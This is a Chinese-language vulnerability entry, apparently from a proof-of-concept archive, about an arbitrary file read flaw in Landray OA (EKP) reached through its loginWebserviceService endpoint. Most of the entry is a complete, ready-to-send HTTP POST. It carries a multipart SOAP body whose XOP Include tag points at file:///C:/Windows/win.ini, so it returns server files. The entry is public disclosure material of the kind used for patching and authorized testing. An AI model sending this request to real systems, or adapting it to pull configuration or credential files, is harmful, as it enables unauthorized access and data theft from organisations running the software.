---
title: 蓝凌OA loginWebserviceService 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: landray
product: 蓝凌EKP
published: '2024-12-13'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8587.html
biupoc_url: https://poc.biu.life/ti/u572oQKqo0xPpVBqlXfHCDgnv3eSKZ6zb3odE2R0bubWGTFS-CgBd138kDcjL7vBLfPTPq_lvkegfgZXn-FQonLiWyRS1E09kl-LyWrc
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://ddpoc.com/DVB-2024-8587.html
- https://developer.volcengine.com/articles/7381543614968496138
- https://zhuanlan.zhihu.com/p/637421624
- https://www.cnblogs.com/thelostworld/p/14769730.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%93%9D%E5%87%8COA-custom.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/596504.html
---

# 蓝凌OA loginWebserviceService 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u572oQKqo0xPpVBqlXfHCDgnv3eSKZ6zb3odE2R0bubWGTFS-CgBd138kDcjL7vBLfPTPq_lvkegfgZXn-FQonLiWyRS1E09kl-LyWrc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：蓝凌EKP
- **收录日期**：2024-12-13
- **PoC 状态**：Public

## 描述

蓝凌oa办公系统是用于即时办公通讯的oa办公工具。深圳市蓝凌软件股份有限公司数字OA存在任意文件读取漏洞，攻击者可利用该漏洞获取服务器相关信息。

## PoC

```http
POST /sys/webservice/loginWebserviceService HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.3319.102 Safari/537.36
Connection: close
Content-Type: multipart/related; boundary=----4upt9dwdca8rtwq9osuz
SOAPAction: ""
Accept-Encoding: gzip, deflate
 
------4upt9dwdca8rtwq9osuz
Content-Disposition: form-data; name="a"
 
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://sso.authentication.sys.kmss.landray.com/">
<soapenv:Header/>
<soapenv:Body>
    <web:getLoginSessionId>
        <arg0>
            <beginTimeStamp>a</beginTimeStamp>
            <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///C:/Windows/win.ini"/></count>
        </arg0>
    </web:getLoginSessionId>
</soapenv:Body>
</soapenv:Envelope>
------4upt9dwdca8rtwq9osuz--
```

独立文件：[`pocs/2024/2024_蓝凌oa-loginwebserviceservice-任意文件读取漏洞.http`](../../pocs/2024/2024_蓝凌oa-loginwebserviceservice-任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8587.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://ddpoc.com/DVB-2024-8587.html
- https://developer.volcengine.com/articles/7381543614968496138
- https://zhuanlan.zhihu.com/p/637421624
- https://www.cnblogs.com/thelostworld/p/14769730.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%93%9D%E5%87%8COA-custom.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/596504.html
